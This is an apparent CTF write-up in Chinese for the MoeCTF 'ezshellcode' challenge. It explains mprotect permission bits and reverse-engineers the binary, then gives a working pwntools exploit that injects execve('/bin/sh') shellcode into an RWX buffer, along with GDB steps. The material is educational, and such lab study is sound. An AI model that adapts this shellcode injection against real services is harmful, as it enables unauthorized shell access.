---
aliases:
  - "/knowledge/class/1_2025moe/%E5%8A%A8%E6%80%81/04-ezshellcode/"
---
# [2] ezshellcode —— 自己给内存开权限，再写 shellcode

> 上一题是「返回到程序自己的代码」。这题把后门拿掉了：
> **程序里没有 `system`**，你想执行什么，只能自己写机器码，而且**得先让那块内存变成可执行**。
>
> 这题考三样东西：`mmap` / `mprotect` 的权限位、shellcode 是什么、以及为什么 x86 和 arm 的 shellcode 不能混用。

## 1. 附件与保护

```
pwn  (ELF 64-bit, 动态链接, not stripped)
```

| 保护 | 状态 |
|---|---|
| Arch | amd64 |
| PIE | 开启（DYN） |
| Canary | 开启 |
| NX | 开启 |
| RELRO | Full |

**NX 开着**——栈和堆不可执行，所以不能「往栈上写 shellcode 再跳过去」。
但程序自己用 `mmap` 要了一块内存，还贴心地让你选权限。这就给了可乘之机。

### 1.1 看导入表

```bash
objdump -R ./pwn | grep -E 'mmap|mprotect|read|system'
```

```
R_X86_64_JUMP_SLOT  mmap@GLIBC_2.2.5
R_X86_64_JUMP_SLOT  mprotect@GLIBC_2.2.5
R_X86_64_JUMP_SLOT  read@GLIBC_2.2.5
R_X86_64_JUMP_SLOT  puts@GLIBC_2.2.5
```

**注意：没有 `system`。** 所以这条路必须走 shellcode。

## 2. 前置知识：mmap / mprotect 的权限位

Linux 的内存页有三类权限，用位掩码表示：

| 常量 | 值 | 含义 |
|---|---|---|
| `PROT_NONE` | 0 | 不可访问 |
| `PROT_READ` | 1 | 可读 |
| `PROT_WRITE` | 2 | 可写 |
| `PROT_EXEC` | 4 | **可执行** |

它们可以按位或：

| 组合 | 值 | 含义 |
|---|---|---|
| `PROT_READ\|PROT_WRITE` | 3 | 可读可写，**不能执行** |
| `PROT_READ\|PROT_EXEC` | 5 | 可读可执行 |
| **`PROT_READ\|WRITE\|EXEC`** | **7** | **可读可写可执行（RWX）** ← 我们要的 |

`mprotect(addr, len, prot)` 就是「把 `addr` 开始 `len` 字节的内存改成 `prot` 权限」。

## 3. 逆向分析

### 3.1 main 的骨架

```asm
00000000000012ee <main>:
  130e:  call   init
  1313:  mov    r9d,0x0                     ; offset = 0
  1319:  mov    r8d,0xffffffff              ; fd = -1（匿名映射）
  131f:  mov    ecx,0x22                    ; flags = MAP_PRIVATE|MAP_ANONYMOUS
  1324:  mov    edx,0x3                     ; prot = PROT_READ|PROT_WRITE  ← 只能是 RW
  1329:  mov    esi,0x1000                  ; len = 0x1000（一页）
  132e:  mov    edi,0x0                     ; addr = NULL，让内核挑
  1333:  call   mmap@plt                    ; ★ 先要一块 RW 内存
  1338:  mov    [rbp-0x10],rax              ; 保存这块内存的地址
  133c:  cmp    QWORD PTR [rbp-0x10],-1
  1341:  jne    135c                        ; mmap 失败则 perror + exit
  1360:  mov    edx,0x1000
  1365:  memset(buf, 0, 0x1000)
  1372:  mov    DWORD PTR [rbp-0x18],0x0     ; 标记：还没选过权限
  1379:  mov    DWORD PTR [rbp-0x1c],0x0     ; 变量：即将传给 mprotect 的 prot
  ...    （打印一堆提示语）
  13cb:  lea    rax,[rbp-0x20]
  13e1:  call   scanf                        ; ★ scanf("%d", &choice) 读菜单
  13e7:  call   getchar                      ; 清掉行尾换行
```

### 3.2 菜单：四个选项对应四个权限

```asm
  13fb:  mov    eax,[rbp-0x20]              ; choice
  13fe:  cmp    eax,0x4
  1401:  je     149f                        ; choice == 4
  ...
  142d:  cmp    eax,0x1
  1421:  je     142d                        ; choice == 1
  1426:  je     1455                        ; choice == 2
  1413:  je     147a                        ; choice == 3
```

四条分支分别把 `[rbp-0x1c]`（也就是 prot）设成：

| 选项 | 汇编 | prot | 权限 | 能执行吗 |
|---|---|---|---|---|
| 1 | `mov [rbp-0x1c],0x1` | 1 | `PROT_READ` | ❌ 只能读 |
| 2 | `mov [rbp-0x1c],0x3` | 3 | `PROT_READ\|WRITE` | ❌ 不能执行 |
| 3 | `mov [rbp-0x1c],0x4` | 4 | `PROT_EXEC` | ⚠️ 能执行但不能写（写完再改也行） |
| **4** | `mov [rbp-0x1c],0x7` | **7** | **`RWX`** | ✅ **正是我们要的** |

```asm
  14dd:  mov    edx,[rbp-0x1c]              ; prot
  14e4:  mov    esi,0x1000                  ; len
  14ec:  call   mprotect@plt                ; ★ mprotect(buf, 0x1000, prot)
  150f:  puts("You have now changed the permissions of the shellcode area.")
  151e:  puts("If you can't input your shellcode, think about the permissions you just set.")
  152d:  mov    rax,[rbp-0x10]
  1536:  mov    rsi,rax
  1539:  mov    edi,0x0
  153e:  call   read                        ; ★ read(0, buf, 0x1000) 读我们的 shellcode
  1543:  mov    rdx,[rbp-0x10]
  154c:  call   rdx                          ; ★★ call buf —— 直接执行！
```

**最后一行的 `call rdx` 是本题的灵魂**：程序主动把控制权交给了那块内存。

还有个细节：如果选过之后又选一次，会打印 `"You can only make one change!"`（`[rbp-0x18]` 标记已用）。
所以**只有一次选择机会**。

### 3.3 有没有别的路

理论上选 3（`PROT_EXEC`，只有执行权限）也能跑——因为 `read` 在 `mprotect` **之后**才执行，
此时内存已经没有写权限，`read` 会失败（-EFAULT），buf 里是 memset 过的 0，跳过去就崩。
所以**必须选 4**（RWX），既让 `read` 写得进去，又让 `call rdx` 执行得了。

## 4. shellcode 是什么

shellcode 就是「一段能被执行、并且干我们想干的事」的**机器码字节串**。

这题没有 `system`，所以我们让 shellcode 自己去发起系统调用：

```
execve("/bin/sh", NULL, NULL)
```

在 x86-64 Linux 上，系统调用的约定是：

| 寄存器 | 放什么 |
|---|---|
| `rax` | 系统调用号（`execve` = 59 = `0x3b`） |
| `rdi` | 第 1 个参数（`"/bin/sh"` 的地址） |
| `rsi` | 第 2 个参数（`argv`，给 NULL 也行） |
| `rdx` | 第 3 个参数（`envp`，给 NULL） |
| 指令 | `syscall` |

手写太麻烦，pwntools 直接给你生成：

```python
>>> from pwn import *
>>> context(arch='amd64', os='linux')
>>> sc = asm(shellcraft.sh())
>>> len(sc)
48
```

生成的 48 字节大致是：

```asm
push   0x68                      ; "h"
mov    rax, 0x732f6e69622f       ; "/bin/s"
push   rax
mov    rdi, rsp                  ; rdi = "/bin/sh"
xor    esi, esi                  ; argv  = NULL
xor    edx, edx                  ; envp  = NULL
push   59                        ; execve 的系统调用号
pop    rax
syscall
```

> ⚠️ **一定要先设 `context.arch='amd64'`**。
> `shellcraft` 按 `context` 里的架构生成指令；忘了设就默认是 `i386`，
> 生成出来的是 32 位 shellcode，扔到 64 位程序上必崩。

## 5. 利用

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""[2] ezshellcode —— 自选内存权限 + 手写 shellcode"""
from pwn import *
context(arch='amd64', os='linux', log_level='info')
D = '/home/kali/moe/2 ezshellcode'

def start():
    return remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process(D + '/pwn', cwd=D)

io = start()

io.sendlineafter(b'Choose wisely!', b'4')                  # ① 4 => prot = 7 (RWX)
io.recvuntil(b'permissions of the shellcode area.')        # ② 等 mprotect 生效的提示
sc = asm(shellcraft.sh())                                  # ③ 生成 execve("/bin/sh")
log.info(f"shellcode len = {len(sc)}")
io.send(sc)                                                 # ④ 发 shellcode，程序会 call rdx
io.sendline(b'echo PWNED; cat flag 2>/dev/null')

print(io.recvall(timeout=3).decode(errors='replace'))
```

时序说明（对不上就会卡住）：

```
程序: In a ret2text exploit, we can use code in the .text segment.
程序: But now, there is no 'system' function available there.
程序: How can you get the flag now? Perhaps you should use shellcode.
程序: But what is shellcode? What can you do with it? And how can you use it?
程序: I will give you some choices. Choose wisely!
      ↓ scanf("%d")   ← 我们发 "4"
程序: You have now changed the permissions of the shellcode area.
程序: If you can't input your shellcode, think about the permissions you just set.
      ↓ read(0, buf, 0x1000)   ← 我们发 shellcode
程序: call rdx  → 执行 shellcode → /bin/sh
```

两个坑：

1. **锚点用 `Choose wisely!` 而不是 `>`**。这题没有 `>` 提示，猜错就一直等。
2. **`recvuntil` 要等到 mprotect 之后的字符串**，否则可能 shellcode 的字节被吃掉一部分。

### 实测结果

```
[*] shellcode len = 48
If you can't input your shellcode, think about the permissions you just set.
PWNED
moectf{local_test_flag_2025}
```

## 6. GDB 调试命令

这题调试的看点是：**内存权限真的变了没**、**`call rdx` 跳到了哪**。

### 6.1 从「RW」到「RWX」——用 `vmmap` 眼见为实

```bash
gdb -q ./pwn
```

```gdb
b *main+0x68        # mmap 返回之后
r
p/x $rax            # 这块内存的地址，比如 0x7ffff7ffb000
vmmap               # pwndbg：看整张内存表
```

在 `vmmap` 里找到 `$rax` 那一行，这时候应该是：

```
0x7ffff7ffb000  0x7ffff7ffc000  0x1000  rw-   ← 可读可写，不可执行
```

### 6.2 选完权限再看一次

```gdb
b *main+0x1ef       # 0x14dd，mprotect 调用前
c
```
输入 `4`，然后：

```gdb
p/d $edx            # prot 参数 → 应为 7
p/x $rdi            # 目标地址
p/d $esi            # 长度 → 0x1000
ni                  # 执行 mprotect
vmmap
```

这次那一行会变成：

```
0x7ffff7ffb000  0x7ffff7ffc000  0x1000  rwx   ← ★ 可执行了
```

> **这就是本题的全部魔法**。如果你选了 2，这里会是 `rw-`，
> 然后 `call rdx` 立刻 SIGSEGV（`NX` 保护生效），在 gdb 里会看到
> `Program received signal SIGSEGV, Segmentation fault.` 而 rip 正好是那块地址。

### 6.3 看 shellcode 有没有写进去

```gdb
b *main+0x258       # 0x154c，call rdx 那条指令
c
x/16i $rdx          # ★ 把我们的 shellcode 反汇编出来看
x/48xb $rdx         # 按字节看，和 python 里的 sc 对比
```

`x/16i $rdx` 输出应该像：

```
0x7ffff7ffb000:  push   0x68
0x7ffff7ffb002:  movabs rax,0x732f6e69622f
0x7ffff7ffb00c:  push   rax
0x7ffff7ffb00d:  mov    rdi,rsp
...
0x7ffff7ffb02b:  syscall
```

**能在 gdb 里把它反汇编出来，就说明权限对了、字节也对了。**

### 6.4 单步进 shellcode

```gdb
si                  # 执行 call rdx，进入 shellcode
si
si
```

观察 `rdi` 是不是指向 `"/bin/sh"`：

```gdb
finish              # 或在 syscall 处停
x/s $rdi            # "/bin/sh"
info registers rax  # 0x3b = 59 = execve
```

### 6.5 用 python 直接验证 shellcode

不用 gdb 也能查：

```python
>>> from pwn import *
>>> context(arch='amd64', os='linux')
>>> print(disasm(asm(shellcraft.sh())))
```

输出就是一串反汇编，和 gdb 里 `x/16i` 看到的一致。

### 6.6 pwntools 挂 gdb

```python
io = start()
gdb.attach(io, gdbscript='''
b *main+0x1ef
b *main+0x258
c
''')
pause()
io.sendlineafter(b'Choose wisely!', b'4')
io.recvuntil(b'permissions of the shellcode area.')
io.send(asm(shellcraft.sh()))
```

### 6.7 命令速查

| 命令 | 作用 |
|---|---|
| `vmmap` | ★ 看内存权限，确认 `rw-` → `rwx` |
| `p/d $edx` | 看 mprotect 的 prot 参数（应为 7） |
| `x/16i $rdx` | ★ 反汇编 shellcode，确认字节写对了 |
| `si` | 单步，跟着 `call rdx` 进 shellcode |
| `info registers rax` | 确认 `rax == 0x3b`（execve） |
| `x/s $rdi` | 确认指向 `"/bin/sh"` |
| `disasm` / `asm`（pwntools） | 在 python 侧核对指令 |
